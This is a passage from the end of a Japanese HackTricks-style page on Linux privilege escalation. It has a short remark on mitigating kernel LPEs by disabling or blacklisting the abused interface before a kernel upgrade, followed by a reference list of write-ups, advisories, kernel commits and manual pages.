この種の緩和策は、ほかのカーネルLPEでも覚えておく価値がある。悪用が特定の任意インターフェースに依存するなら、そのインターフェースを無効化またはブラックリストに登録することで、カーネル全体をアップグレードできるようになる前でも悪用経路を断てる場合がある。<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HTB Bamboo – ユーザー書き込み可能なPaperCutディレクトリにあるroot実行スクリプトの乗っ取り](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Copy Fail（CVE-2026-31431）FAQ](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [CVE-2026-31431に関するOpenwall oss-securityの開示情報](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux安定版の修正: crypto: algif_aead - インプレースではなく別領域で動作する方式に差し戻し](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — CVE-2026-31431アドバイザリ](https://copy.fail/)
- [7] [Theori / Xintの技術解説](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyCloneリポジトリ / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Linux LPE亜種DirtyClone（CVE-2026-43503）の分析と悪用](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linuxの修正: net: skb: `__pskb_copy_fclone()`で`SKBFL_SHARED_FRAG`を保持（`48f6a5356a33`）](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Linuxの先行緩和策: スプライスされたUDPパケットに`SKBFL_SHARED_FRAG`を設定（`f4c50a4034e6`）](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — Debianマニュアルページ](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Linuxカーネルのドキュメント](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIMEアプリケーションの関連付け](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Shared MIME-info仕様](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Desktop Entry仕様](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig言語](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux cryptoのMakefile](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001：LinuxカーネルのAF_ALGページキャッシュの脆弱性](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB：Nexus](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [systemdジェネレーターのドキュメント](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Linux検知エンジニアリング：永続化メカニズム](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB：MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
